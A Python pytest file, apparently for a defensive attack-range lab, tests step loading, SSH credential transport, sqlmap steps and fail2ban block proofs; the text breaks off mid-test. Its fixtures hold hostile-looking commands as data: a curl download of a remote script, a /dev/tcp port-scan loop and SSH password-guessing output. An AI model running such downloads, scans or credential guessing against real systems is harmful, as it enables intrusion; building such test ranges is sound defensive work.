"""The path of a range: its loader rules, the docker exec of a step, what happened, timing and the goal check.

Nothing here starts Docker. The steps are read against range one's hosts and
small technique YAMLs written by each test, and the daemon's events are lines
built in the test in the form `docker events --format '{{json .}}'` prints.
"""

import copy
import dataclasses
import hashlib
import io
import json
import shlex
import tarfile
import textwrap
from pathlib import Path
from types import SimpleNamespace

import pytest
import yaml

from bluefire_lab.range import block_proof, build, engine, sqlmap_step, transport
from bluefire_lab.range import path as range_path
from bluefire_lab.range import spec as range_spec

RANGE_ONE = Path(__file__).parents[1] / "range" / "range-one.yaml"
GUID = "11111111-2222-3333-4444-555555555555"
SSH_DENIAL = {
    "phase": "step",
    "target_host": "web",
    "target_port": 22,
    "exit_code": 255,
    "reason": "connection-refused",
}


def technique(tmp_path: Path, test: str, name: str = "T1000") -> Path:
    """An atomics folder with one technique YAML of one test, given as the lines under its name."""

    folder = tmp_path / "atomics"
    (folder / name).mkdir(parents=True, exist_ok=True)
    (folder / name / f"{name}.yaml").write_text(
        f"attack_technique: {name}\n"
        "display_name: Example\n"
        "atomic_tests:\n"
        "- name: Example test\n"
        f"  auto_generated_guid: {GUID}\n"
        "  description: An example.\n"
        "  supported_platforms: [linux]\n" + textwrap.indent(textwrap.dedent(test), "  "),
        encoding="utf-8",
    )
    return folder


DOWNLOAD = """\
    input_arguments:
      remote_url:
        description: what to fetch
        type: string
        default: https://example.com/a.sh
    executor:
      name: sh
      command: |
        curl -sO #{remote_url}
      cleanup_command: rm -f a.sh
    """

DOWNLOAD_WITH_PREREQ = """\
    input_arguments:
      remote_url:
        description: what to fetch
        type: string
        default: https://example.com/a.sh
    dependency_executor_name: sh
    dependencies:
      - description: a working folder
        prereq_command: test -d /tmp
        get_prereq_command: null
    executor:
      name: sh
      command: |
        curl -sO #{remote_url}
      cleanup_command: rm -f a.sh
    """

SCAN = """\
    input_arguments:
      host:
        description: host to scan
        type: string
        default: 192.168.1.1
    executor:
      name: bash
      command: for port in 22 80; do (echo >/dev/tcp/#{host}/$port) && echo port $port is open; done
    """

COPY = """\
    input_arguments:
      domain:
        description: target SSH domain
        type: url
        default: target.example.com
    executor:
      name: sh
      command: |
        ssh #{domain} "cat /etc/hostname" > ./out.txt
    """


def a_step(**changes) -> dict:
    step = {
        "id": "s01",
        "technique": "T1000",
        "guid": GUID,
        "name": "Example test",
        "host": "web",
        "account": "webadmin",
        "workdir": "/tmp",
        "args": {"remote_url": "http://inet/a.sh"},
        "cleanup": "after_check",
        "check": {"output_contains": "done"},
    }
    step.update(changes)
    return step


def load(tmp_path: Path, test: str, *steps: dict, goal: dict | None = None) -> range_path.Plan:
    spec = range_spec.load(RANGE_ONE)
    path = {"steps": list(steps)}
    if goal is not None:
        path["goal"] = goal
    return range_path.load(spec, path, technique(tmp_path, test))


def transport_spec() -> range_spec.Spec:
    spec = range_spec.load(RANGE_ONE)
    attacker = spec.hosts["attacker"]
    spec.hosts["attacker"] = dataclasses.replace(
        attacker,
        known_hosts=(*attacker.known_hosts, range_spec.KnownHosts("root", ("web",))),
    )
    return spec


def ssh_transport(
    kind: str = "password-list",
    path: str = "/tmp/credstuffuserpass.txt",
    from_step: str = "s01",
) -> dict:
    return {
        "kind": "ssh",
        "source": "attacker",
        "target": "web",
        "account": "webadmin",
        "credential": {"kind": kind, "path": path, "from_step": from_step},
    }


def entry_step() -> dict:
    return a_step(
        id="s01",
        host="attacker",
        to="web",
        account="root",
        args={"remote_url": "http://web/a.sh"},
    )


def transported_step(tmp_path: Path, test: str = DOWNLOAD_WITH_PREREQ) -> range_path.Step:
    document = {
        "steps": [entry_step(), a_step(id="s02", transport=ssh_transport())],
    }
    return range_path.load(transport_spec(), document, technique(tmp_path, test)).steps[1]


def test_a_step_that_reaches_a_host_it_shares_a_network_with_loads(tmp_path: Path) -> None:
    plan = load(tmp_path, DOWNLOAD, a_step())

    step = plan.steps[0]
    assert step.attack == ("sh", "-c", "curl -sO http://inet/a.sh")
    assert step.undo == ("sh", "-c", "rm -f a.sh")
    assert plan.upload_host == "inet"


@pytest.mark.parametrize(
    ("kind", "credential_path"),
    [
        ("password-list", "/tmp/credstuffuserpass.txt"),
        ("password", "/run/bluefire/release-manager.password"),
    ],
)
def test_a_step_can_opt_in_to_a_validated_ssh_route_from_its_own_earlier_step(
    tmp_path: Path, kind: str, credential_path: str
) -> None:
    document = {
        "steps": [
            entry_step(),
            a_step(
                id="s02",
                transport=ssh_transport(kind, credential_path),
            ),
        ]
    }

    step = range_path.load(transport_spec(), document, technique(tmp_path, DOWNLOAD)).steps[1]

    assert step.transport == transport.SshTransport(
        source="attacker",
        target="web",
        account="webadmin",
        credential=transport.Credential(kind, credential_path, "s01"),
    )


def test_transport_provenance_cannot_cross_named_routes(tmp_path: Path) -> None:
    document = named_path(
        ("password-door", [entry_step()]),
        ("web-door", [a_step(id="s02", transport=ssh_transport())]),
        default="web-door",
    )

    with pytest.raises(range_spec.SpecError, match="from_step 's01' must name an earlier path step"):
        range_path.load(transport_spec(), document, technique(tmp_path, DOWNLOAD))


def test_atomic_path_transport_accepts_only_the_two_password_credential_forms(tmp_path: Path) -> None:
    document = {
        "steps": [
            entry_step(),
            a_step(id="s02", transport=ssh_transport("key", "/tmp/recovered-key")),
        ]
    }

    with pytest.raises(range_spec.SpecError, match="credential.kind must be password or password-list"):
        range_path.load(transport_spec(), document, technique(tmp_path, DOWNLOAD))


@pytest.mark.parametrize(
    ("test", "step", "message"),
    [
        (
            DOWNLOAD,
            a_step(args={"remote_url": "https://example.org/a.sh"}),
            "step s01: the command names example.org (in a URL, after an @, or in /dev/tcp or /dev/udp), "
            "which is not a host of the spec",
        ),
        (
            DOWNLOAD,
            a_step(args={"remote_url": "http://10.0.0.5/a.sh"}),
            "step s01: the command holds the IP address 10.0.0.5",
        ),
        (
            DOWNLOAD,
            a_step(args={"remote_url": "http://[fd00::1]/a.sh"}),
            "step s01: the command holds the IP address fd00::1",
        ),
        (
            SCAN,
            a_step(host="attacker", account="root", args={"host": "db"}, cleanup="none"),
            "step s01: the command names db (in a URL, after an @, or in /dev/tcp or /dev/udp), "
            "which shares no network with attacker",
        ),
        (
            DOWNLOAD,
            a_step(args={"remote_url": "http://{ip:inet@edge}/a.sh"}),  # pragma: allowlist secret
            "step s01: the input argument remote_url holds {ip:...}, which is filled in only in checks",
        ),
        (
            SCAN,
            a_step(args={"host": "build"}),
            "step s01 (T1000 " + GUID + "): 'Example test' has no published cleanup, so cleanup must be none",
        ),
        (
            DOWNLOAD,
            a_step(args={}),
            "write out every declared input argument, even at its default (remote_url: 'https://example.com/a.sh')",
        ),
        (
            COPY,
            a_step(args={"domain": "deploy@outside"}, cleanup="none"),
            "step s01: the input argument domain names 'outside', which is not a host of the spec",
        ),
        (
            DOWNLOAD,
            a_step(to="outside"),
            "step s01 goes to 'outside', which is not a host of the spec",
        ),
        (
            SCAN,
            a_step(to="build", args={"host": "db"}, cleanup="none"),
            "step s01 reaches db, which its to does not name: add db to the step's to",
        ),
        (
            DOWNLOAD,
            a_step(host="manager"),
            "step s01 runs on 'manager': name a host of the spec other than the manager",
        ),
        (DOWNLOAD, a_step(account="deploy"), "step s01 runs as 'deploy', which is not an account of web"),
        (DOWNLOAD, a_step(timeout=0), "step s01: timeout must be a number of seconds from 1 to 3600"),
        (
            DOWNLOAD,
            a_step(cleanup="later"),
            "cleanup is one of after_check, after_path, none",
        ),
        (
            DOWNLOAD,
            a_step(check={"host": "web", "run": "grep -q {ip:attacker@inside} /var/log/auth.log"}),
            "step s01: check: {ip:attacker@inside} must name a host of the spec and one of its networks",
        ),
    ],
)
def test_the_loader_refuses_a_step_and_names_it_and_the_fix(
    tmp_path: Path, test: str, step: dict, message: str
) -> None:
    with pytest.raises(range_spec.SpecError) as refused:
        load(tmp_path, test, step)

    assert message in str(refused.value)


def test_a_test_without_a_published_cleanup_runs_none_although_upstream_gives_an_empty_one(
    tmp_path: Path,
) -> None:
    plan = load(tmp_path, SCAN, a_step(args={"host": "build"}, cleanup="none"))

    assert plan.steps[0].undo is None


def test_two_steps_with_the_same_id_are_refused(tmp_path: Path) -> None:
    with pytest.raises(range_spec.SpecError, match="another step has the same id"):
        load(tmp_path, DOWNLOAD, a_step(), a_step())


def named_path(*routes: tuple[str, list[dict]], default: str = "password-door") -> dict:
    return {
        "default_route": default,
        "routes": [{"name": name, "steps": steps} for name, steps in routes],
    }


def shop_document(*later_steps: dict) -> tuple[range_spec.Spec, dict]:
    """A small named route with range one's exact tool step and optional Atomic steps."""

    document = range_spec.read(RANGE_ONE.read_text(encoding="utf-8"))
    shop = next(route for route in document["path"]["routes"] if route["name"] == "shop")
    path = {
        "default_route": "shop",
        "routes": [{"name": "shop", "steps": [copy.deepcopy(shop["steps"][0]), *later_steps]}],
    }
    document["path"] = path
    text = yaml.safe_dump(document, sort_keys=False)
    return range_spec.parse(document, text, RANGE_ONE.parent), path


def release_transport(path: str = sqlmap_step.PASSWORD_FILE) -> dict:
    return {
        "kind": "ssh",
        "source": "attacker",
        "target": "web",
        "account": "release-manager",
        "credential": {"kind": "password", "path": path, "from_step": "t01"},
    }


def test_typed_sqlmap_step_plans_without_an_atomic_file_and_keeps_exact_vectors(tmp_path: Path) -> None:
    spec, document = shop_document()

    plan = range_path.load(spec, document, tmp_path / "atomics")

    assert plan.route == "shop"
    assert [step.id for step in plan.steps] == ["t01"]
    step = plan.steps[0]
    invocation = sqlmap_step.parse("sqlmap", step.args)
    assert step.tool == "sqlmap" and step.technique is None and step.guid is None
    assert (step.setup_argv, step.attack, step.published_argv, step.post_argv) == (
        invocation.setup_argv,
        invocation.launch_argv,
        invocation.published_argv,
        invocation.post_argv,
    )


def test_the_web_firewall_proof_view_names_the_real_closed_sqlmap_request(tmp_path: Path) -> None:
    spec, document = shop_document()
    step = range_path.load(spec, document, tmp_path / "atomics").steps[0]
    run = SimpleNamespace(
        manifest={"path": {"steps": []}},
        out=tmp_path,
        web_firewall_cursor=lambda: {"offset": 0},
    )
    executor = range_path.Executor(
        run,
        range_path.Plan((step,), None, None, "shop"),
        {"attacker": {"edge": "10.0.0.2"}, "web": {"edge": "10.0.0.3"}},
    )

    shown = executor.proof_view(step, {"id": "t01"})

    assert shown["_source_ip"] == "10.0.0.2"
    assert shown["_source_host"] == "attacker"
    assert shown["_target_host"] == "web"
    assert shown["_request"] == {
        "uri_path": "/search.php",
        "request_method": "GET",
        "user_agent_prefix": "sqlmap/",
    }


def test_dual_candidate_step_records_the_candidate_with_positive_runtime_proof(tmp_path: Path) -> None:
    step = dataclasses.replace(
        transported_step(tmp_path),
        blocked_by=("ssh-account", "fail2ban-sshd"),
    )
    calls = []

    class Delegate:
        def before(self, response_id, view):
            calls.append(("account-before", response_id, view["id"]))
            return {"alert_offset": 7}

        def after(self, response_id, view, cursor):
            calls.append(("account-after", response_id, view["id"], cursor))
            return block_proof.BlockProof("fail", "the account response was not active")

    def fail2ban_cursor(**identity):
        calls.append(("fail2ban-before", identity))
        return {"journal_cursor": "s=41"}

    def fail2ban_finish(cursor):
        calls.append(("fail2ban-finish", cursor))

    def fail2ban_proof(cursor, **identity):
        calls.append(("fail2ban-after", cursor, identity))
        return {
            "response_id": "fail2ban-sshd",
            "source_ip": identity["source_ip"],
            "ssh_denial": identity["ssh_denial"],
        }

    run = SimpleNamespace(
        manifest={"path": {"steps": []}},
        out=tmp_path,
        block_proofs=Delegate(),
        fail2ban_cursor=fail2ban_cursor,
        fail2ban_finish=fail2ban_finish,
        fail2ban_proof=fail2ban_proof,
    )
    executor = range_path.Executor(
        run,
        range_path.Plan((step,), None, None, "ssh"),
        {"attacker": {"edge": "10.0.0.2"}, "web": {"edge": "10.0.0.3"}},
    )
    record = {"id": "s02"}

    cursors = executor.prepare_block(step, record)
    cursors = executor.finish_block(step, record, cursors)
    proof = executor.prove_block(step, record, cursors, SSH_DENIAL)

    identity = {
        "step_id": "s02",
        "source_host": "attacker",
        "target_host": "web",
        "source_ip": "10.0.0.2",
    }
    assert calls == [
        ("account-before", "ssh-account", "s02"),
        ("fail2ban-before", identity),
        ("fail2ban-finish", {"journal_cursor": "s=41"}),
        ("account-after", "ssh-account", "s02", {"alert_offset": 7}),
        (
            "fail2ban-after",
            {"journal_cursor": "s=41"},
            {**identity, "ssh_denial": SSH_DENIAL},
        ),
    ]
    assert proof is not None and proof.result == "pass"
    assert record["block"]["response"] == "fail2ban-sshd"
    assert record["block"]["at"] == "web"
    assert record["block"]["result"] == "pass"


@pytest.mark.parametrize(
    ("exit_code", "stderr"),
    [
        (66, "SSH credential file is missing, unreadable, or empty: /tmp/password\n"),
        (127, "sh: 1: sshpass: not found\n"),
        (255, "ssh: Could not resolve hostname web: Temporary failure in name resolution\n"),
        (255, "Host key verification failed.\n"),
        (255, "webadmin@web: Permission denied (publickey,password).\n"),
        (255, "ssh: connect to host web port 22: Connection timed out\n"),
        (255, "ssh: connect to host web port 22: No route to host\n"),
        (255, "ssh: connect to host web port 22: Network is unreachable\n"),
        (255, "ssh: connect to host build port 22: Connection refused\n"),
        (255, "ssh: connect to host web port 2222: Connection refused\n"),
        (
            255,
            "ssh: connect to host web port 22: Connection refused\nHost key verification failed.\n",
        ),
    ],
)
def test_fail2ban_receipt_rejects_local_or_unrelated_ssh_errors(exit_code, stderr) -> None:
    assert range_path.ssh_denial_receipt(exit_code, stderr, phase="step") is None


@pytest.mark.parametrize("line_end", ["\n", "\r\n"])
def test_fail2ban_receipt_binds_exact_web_ssh_refusal_and_phase(line_end) -> None:
    receipt = range_path.ssh_denial_receipt(
        255,
        f"ssh: connect to host web port 22: Connection refused{line_end}",
        phase="prerequisite",
    )

    assert receipt == {**SSH_DENIAL, "phase": "prerequisite"}


GUESSING_OUTPUT = (
    "Pseudo-terminal will not be allocated because stdin is not a terminal.\n"
    "Permission denied, please try again.\n"
    "Pseudo-terminal will not be allocated because stdin is not a terminal.\n"
    "Connection closed by 10.0.0.3 port 22\n"
    + "Pseudo-terminal will not be allocated because stdin is not a terminal.\n"
    "ssh: connect to host web port 22: Connection refused\n" * 3
)
GUESSING_DENIAL = {
    "phase": "step",
    "target_host": "web",
    "target_port": 22,
    "reason": "connection-refused",
    "refused_connections": 3,
}


def test_a_guessing_tests_receipt_counts_the_refused_connections_in_its_own_output() -> None:
    assert range_path.guessing_receipt(GUESSING_OUTPUT) == GUESSING_DENIAL
    assert range_path.guessing_receipt("Permission denied, please try again.\n") is None
    assert range_path.guessing_receipt("ssh: connect to host build port 22: Connection refused\n") is None
    # The many-line output of a guessing test is never the single refusal of the lab's own SSH hop.
    assert range_path.ssh_denial_receipt(255, GUESSING_OUTPUT, phase="step") is None


def test_a_guessing_test_that_the_time_limit_ended_says_so_when_its_output_holds_no_refusal() -> None:
    # A ban that begins while a connection is open leaves the test waiting in it, with no refusal.
    assert range_path.guessing_receipt(WAITING_OUTPUT, True) == WAITING_DENIAL
    assert range_path.guessing_receipt(WAITING_OUTPUT, False) is None
    # Refused connections are counted whether or not the limit ended the test.
    assert range_path.guessing_receipt(GUESSING_OUTPUT, True) == GUESSING_DENIAL


WAITING_OUTPUT = (
    "Pseudo-terminal will not be allocated because stdin is not a terminal.\n"
    "Permission denied, please try again.\n"
) * 5 + "Pseudo-terminal will not be allocated because stdin is not a terminal.\n"
WAITING_DENIAL = {
    "phase": "step",
    "target_host": "web",
    "target_port": 22,
    "reason": "ended-by-time-limit",
    "refused_connections": 0,
}


def guessing_step(tmp_path: Path) -> range_path.Step:
    document = {"steps": [{**entry_step(), "blocked_by": "fail2ban-sshd", "cleanup": "none"}]}
    return range_path.load(transport_spec(), document, technique(tmp_path, DOWNLOAD)).steps[0]


def run_guessing_step(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, stderr: str, proof, timed_out: bool = True
):
    """One guessing step with the engine's fail2ban hooks, ended by the lab's time limit or by itself."""

    step = guessing_step(tmp_path)
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    order = []
    run.fail2ban_cursor = lambda **identity: order.append("cursor") or {"journal_cursor": "s=1"}
    run.fail2ban_finish = lambda cursor: order.append("finish")

    def fail2ban_proof(_cursor, **identity):
        order.append(("proof", identity["ssh_denial"]))
        return proof(identity)

    run.fail2ban_proof = fail2ban_proof
    executor = range_path.Executor(
        run,
        range_path.Plan((step,), None, None, "ssh"),
        {"attacker": {"edge": "10.0.0.2"}, "web": {"edge": "10.0.0.3"}},
    )

    def execute(_step, _tag, argv, _timeout, folder, name):
        order.append(("exec", name))
        (folder / f"{name}.stdout").write_text("", encoding="utf-8")
        (folder / f"{name}.stderr").write_text(stderr, encoding="utf-8")
        return {
            "command": ["docker", "exec", *argv],
            "exit_code": 137 if timed_out else 255,
            "timed_out": timed_out,
            "stopped": False,
            "stderr": stderr,
            "started_ns": 1_000_000_000,
            "ended_ns": 301_000_000_000,
            "seconds": 300.0,
            "time_source": "daemon",
        }

    monkeypatch.setattr(executor, "exec", execute)
    monkeypatch.setattr(executor, "evaluate", lambda *_: ("fail", [{"kind": "run", "result": "fail"}]))
    monkeypatch.setattr(range_path, "GRACE_SECONDS", 0)
    return executor.step(step), order


def test_a_banned_guessing_step_is_blocked_at_web_although_the_time_limit_ended_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    record, order = run_guessing_step(
        tmp_path,
        monkeypatch,
        GUESSING_OUTPUT,
        lambda identity: {"response_id": "fail2ban-sshd", "ssh_denial": identity["ssh_denial"]},
    )

    assert order == ["cursor", ("exec", "attack"), "finish", ("proof", GUESSING_DENIAL)]
    assert record["stopped_by_timeout"] is True and record["check"]["result"] == "fail"
    assert record["happened"] == range_path.BLOCKED
    assert record["block"]["response"] == "fail2ban-sshd"
    # The step runs on attacker against web: web's SSH door is where it was refused.
    assert record["block"]["at"] == "web"
    assert record["block"]["result"] == "pass"
    assert "refused the test's next 3 connections" in record["why"]


def test_a_banned_guessing_step_left_waiting_in_a_connection_is_blocked_when_the_limit_ends_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    record, order = run_guessing_step(
        tmp_path,
        monkeypatch,
        WAITING_OUTPUT,
        lambda identity: {"response_id": "fail2ban-sshd", "ssh_denial": identity["ssh_denial"]},
    )

    assert order == ["cursor", ("exec", "attack"), "finish", ("proof", WAITING_DENIAL)]
    assert record["happened"] == range_path.BLOCKED
    assert record["block"]["at"] == "web" and record["block"]["result"] == "pass"
    assert "still waiting when the lab's time limit ended it" in record["why"]


def test_a_guessing_step_that_met_no_refusal_or_no_ban_is_not_blocked(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def unreachable(_identity):
        raise AssertionError("a test that ended by itself with no refusal must not reach the runtime proof")

    quiet, order = run_guessing_step(
        tmp_path / "quiet", monkeypatch, "Permission denied, please try again.\n", unreachable, False
    )
    unbanned, _ = run_guessing_step(tmp_path / "unbanned", monkeypatch, GUESSING_OUTPUT, lambda _: None)
    # The time limit alone stops nothing: without a ban that the runtime proves, the step is not blocked.
    slow, _ = run_guessing_step(tmp_path / "slow", monkeypatch, WAITING_OUTPUT, lambda _: None)

    assert order == ["cursor", ("exec", "attack"), "finish"]
    assert quiet["happened"] == range_path.NO_EFFECT and quiet["block"]["result"] == "fail"
    assert unbanned["happened"] == range_path.NO_EFFECT and unbanned["block"]["result"] == "fail"
    assert slow["happened"] == range_path.NO_EFFECT and slow["block"]["result"] == "fail"


def test_s09_prerequisite_denial_uses_its_real_fail2ban_window_and_absent_effect(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    step = dataclasses.replace(
        transported_step(tmp_path, DOWNLOAD_WITH_PREREQ),
        id="s09",
        cleanup="after_path",
        blocked_by="fail2ban-sshd",
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    order = []

    def fail2ban_cursor(**identity):
        order.append(("cursor", identity))
        return {"journal_cursor": "s=before-prerequisite"}

    def fail2ban_finish(cursor):
        order.append(("finish", cursor))

    def fail2ban_proof(cursor, **identity):
        order.append(("proof", cursor, identity))
        return {
            "response_id": "fail2ban-sshd",
            "source_ip": identity["source_ip"],
            "ssh_denial": identity["ssh_denial"],
        }

    run.fail2ban_cursor = fail2ban_cursor
    run.fail2ban_finish = fail2ban_finish
    run.fail2ban_proof = fail2ban_proof
    executor = range_path.Executor(
        run,
        range_path.Plan((step,), None, None, "ssh"),
        {"attacker": {"edge": "10.0.0.2"}, "web": {"edge": "10.0.0.3"}},
    )

    def execute(_step, tag, argv, _timeout, folder, name):
        order.append(("exec", tag, argv, name))
        assert name == "prereq"
        (folder / "prereq.stdout").write_text("", encoding="utf-8")
        (folder / "prereq.stderr").write_text(
            "ssh: connect to host web port 22: Connection refused\n", encoding="utf-8"
        )
        return {
            "command": ["ssh", "web", *argv],
            "exit_code": 255,
            "daemon_exit_code": 255,
            "timed_out": False,
            "stopped": False,
            "stderr": "ssh: connect to host web port 22: Connection refused\n",
            "started_ns": 1_000_000_000,
            "ended_ns": 2_000_000_000,
            "seconds": 1.0,
            "time_source": "daemon",
        }

    def absent_effect(_check, _step, _stdout):
        order.append(("effect", "fail"))
        return "fail", [{"kind": "run", "result": "fail"}]

    monkeypatch.setattr(executor, "exec", execute)
    monkeypatch.setattr(executor, "evaluate", absent_effect)
    monkeypatch.setattr(range_path, "GRACE_SECONDS", 0)

    record = executor.step(step)

    identity = {
        "step_id": "s09",
        "source_host": "attacker",
        "target_host": "web",
        "source_ip": "10.0.0.2",
    }
    assert order == [
        ("cursor", identity),
        ("exec", "engine:prereq:s09", step.prereqs[0], "prereq"),
        ("finish", {"journal_cursor": "s=before-prerequisite"}),
        ("effect", "fail"),
        (
            "proof",
            {"journal_cursor": "s=before-prerequisite"},
            {**identity, "ssh_denial": {**SSH_DENIAL, "phase": "prerequisite"}},
        ),
    ]
    assert record["prereq_passed"] is False
    assert record["check"]["result"] == "fail"
    assert record["happened"] == range_path.BLOCKED
    assert record["exit_code"] == 255 and record["time_source"] == "daemon"
    assert record["block"]["response"] == "fail2ban-sshd"
    assert record["block"]["result"] == "pass"


def test_local_prerequisite_error_cannot_be_proved_by_active_fail2ban(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    step = dataclasses.replace(
        transported_step(tmp_path, DOWNLOAD_WITH_PREREQ),
        id="s09",
        cleanup="after_path",
        blocked_by="fail2ban-sshd",
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    order = []

    def fail2ban_cursor(**identity):
        order.append(("cursor", identity))
        return {"journal_cursor": "s=before-prerequisite"}

    def fail2ban_finish(cursor):
        order.append(("finish", cursor))

    def fail2ban_proof(_cursor, **_identity):
        raise AssertionError("a local transport error must not reach the runtime proof")

    run.fail2ban_cursor = fail2ban_cursor
    run.fail2ban_finish = fail2ban_finish
    run.fail2ban_proof = fail2ban_proof
    executor = range_path.Executor(
        run,
        range_path.Plan((step,), None, None, "ssh"),
        {"attacker": {"edge": "10.0.0.2"}, "web": {"edge": "10.0.0.3"}},
    )
    local_error = "SSH credential file is missing, unreadable, or empty: /tmp/password\n"

    def execute(_step, tag, argv, _timeout, folder, name):
        order.append(("exec", tag, argv, name))
        (folder / "prereq.stdout").write_text("", encoding="utf-8")
        (folder / "prereq.stderr").write_text(local_error, encoding="utf-8")
        return {
            "command": ["ssh", "web", *argv],
            "exit_code": 66,
            "daemon_exit_code": 66,
            "timed_out": False,
            "stopped": False,
            "stderr": local_error,
            "started_ns": 1_000_000_000,
            "ended_ns": 2_000_000_000,
            "seconds": 1.0,
            "time_source": "daemon",
        }

    def absent_effect(_check, _step, _stdout):
        order.append(("effect", "fail"))
        return "fail", [{"kind": "run", "result": "fail"}]

    monkeypatch.setattr(executor, "exec", execute)
    monkeypatch.setattr(executor, "evaluate", absent_effect)
    monkeypatch.setattr(range_path, "GRACE_SECONDS", 0)

    record = executor.step(step)

    assert [item[0] for item in order] == ["cursor", "exec", "finish", "effect"]
    assert record["prereq_passed"] is False
    assert record["happened"] == range_path.INCONCLUSIVE
    assert record["block"]["response"] == "fail2ban-sshd"
    assert record["block"]["result"] == "fail"
    assert "exact web port 22 connection refusal" in record["why"]
    assert (tmp_path / "raw" / "steps" / "s09" / "stderr").read_text() == local_error


def test_inactive_fail2ban_does_not_move_the_wazuh_candidate_to_the_prerequisite(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    step = dataclasses.replace(
        transported_step(tmp_path, DOWNLOAD_WITH_PREREQ),
        blocked_by=("ssh-account", "fail2ban-sshd"),
    )
    watch = engine.Watch("bluefire-lab-r1", tmp_path / "events.ndjson", inspect=lambda _: None)
    watch.containers.add(ATTACKER_CONTAINER)
    watch.alive = True
    run = a_sealed_run(tmp_path, watch)
    run.containers = {"attacker": ATTACKER_CONTAINER}
    delegate_calls = []

    class Delegate:
        def before(self, response_id, _view):
            delegate_calls.append(response_id)
            return {"alert_offset": 7}

        def after(self, *_args):
            raise AssertionError("an inactive fail2ban prerequisite has no proof cursor")

    run.block_proofs = Delegate()
    executor = range_path.Executor(run, range_path.Plan((step,), None, None, "ssh"), {})

    def execute(_step, _tag, argv, _timeout, folder, name):
        assert name == "prereq"
        (folder / "prereq.stdout").write_text("", encoding="utf-8")
        (folder / "prereq.stderr").write_text("prerequisite failed\n", encoding="utf-8")
        return {
            "command": ["ssh", "web", *argv],
            "exit_code": 1,
            "timed_out": False,
            "stopped": False,
            "stderr": "prerequisite failed\n",
        }

    monkeypatch.setattr(executor, "exec", execute)

    record = executor.step(step)

    assert delegate_calls == []
    assert record["prereq_passed"] is False
    assert record["happened"] == range_path.NOT_ATTEMPTED
    assert "exit_code" not in record and "block" not in record


def test_sqlmap_output_is_the_exact_password_credential_of_the_next_ssh_step(tmp_path: Path) -> None:
    next_step = a_step(
        id="t02",
        account="release-manager",
        transport=release_transport(),
    )
    spec, document = shop_document(next_step)

    plan = range_path.load(spec, document, technique(tmp_path, DOWNLOAD))

    assert [step.id for step in plan.steps] == ["t01", "t02"]
    assert plan.steps[1].transport.credential == transport.Credential(
        "password", sqlmap_step.PASSWORD_FILE, "t01"
    )

    next_step["transport"] = release_transport("/run/bluefire/other.password")
    wrong_spec, wrong_document = shop_document(next_step)
    with pytest.raises(
        range_spec.SpecError, match="must be password at /run/bluefire/release-manager.password"
    ):
        range_path.load(wrong_spec, wrong_document, technique(tmp_path / "wrong", DOWNLOAD))

    independent_spec, independent_document = shop_document(a_step(id="t02"))
    with pytest.raises(range_spec.SpecError, match="every step after published tool t01"):
        range_path.load(
            independent_spec,
            independent_document,
            technique(tmp_path / "independent", DOWNLOAD),
        )


def test_named_path_uses_its_default_or_an_explicit_route(tmp_path: Path) -> None:
    spec = range_spec.load(RANGE_ONE)
    document = named_path(
        ("password-door", [a_step(id="s01")]),
        ("web-door", [a_step(id="s02", args={"remote_url": "http://inet/b.sh"})]),
    )
    atomics = technique(tmp_path, DOWNLOAD)

    default = range_path.load(spec, document, atomics)
    selected = range_path.load(spec, document, atomics, "web-door")

    assert (default.route, [step.id for step in default.steps]) == ("password-door", ["s01"])
    assert (selected.route, [step.id for step in selected.steps]) == ("web-door", ["s02"])


def test_a_named_route_with_a_title_and_a_plain_sentence_runs_as_the_same_route(tmp_path: Path) -> None:
    # The spec's reader takes the two for a recording's stages, so the path must load a route that has them.
    spec = range_spec.load(RANGE_ONE)
    document = named_path(("password-door", [a_step(id="s01")]))
    document["routes"][0].update(title="The password door", plain="Guess a password, then work inward.")

    plan = range_path.load(spec, document, technique(tmp_path, DOWNLOAD))

    assert (plan.route, [step.id for step in plan.steps]) == ("password-door", ["s01"])
    document["routes"][0]["summary"] = "not a key of a route"
    with pytest.raises(range_spec.SpecError, match="path.routes item 1 has unknown keys: summary"):
        range_path.load(spec, document, technique(tmp_path / "again", DOWNLOAD))


def test_section_returns_only_the_default_or_selected_named_route() -> None:
    document = range_spec.read(RANGE_ONE.read_text(encoding="utf-8"))
    document["path"] = named_path(
        ("password-door", [a_step(id="s01")]),
        ("web-door", [a_step(id="s02")]),
    )
    spec = range_spec.parse(document, yaml.safe_dump(document), RANGE_ONE.parent)

    assert [step["id"] for step in range_path.section(spec)["steps"]] == ["s01"]
    assert [step["id"] for step in range_path.section(spec, "web-door")["steps"]] == ["s02"]
    with pytest.raises(range_spec.SpecError, match="unknown route 'missing'"):
        range_path.section(spec, "missing")


def test_named_path_refuses_an_unknown_route_and_a_route_on_a_legacy_path(tmp_path: Path) -> None:
    spec = range_spec.load(RANGE_ONE)
    atomics = technique(tmp_path, DOWNLOAD)
    document = named_path(("password-door", [a_step()]))

    with pytest.raises(range_spec.SpecError, match="unknown route 'missing'"):
        range_path.load(spec, document, atomics, "missing")
    with pytest.raises(range_spec.SpecError, match="one unnamed path"):
        range_path.load(spec, {"steps": [a_step()]}, atomics, "password-door")


def test_named_path_validates_an_unselected_route_before_returning_the_selected_one(
    tmp_path: Path,
) -> None:
    spec = range_spec.load(RANGE_ONE)
    document = named_path(
        ("password-door", [a_step(id="s01")]),
        ("web-door", [a_step(id="s02", account="not-an-account")]),
    )

    with pytest.raises(range_spec.SpecError, match="step s02 runs as 'not-an-account'"):
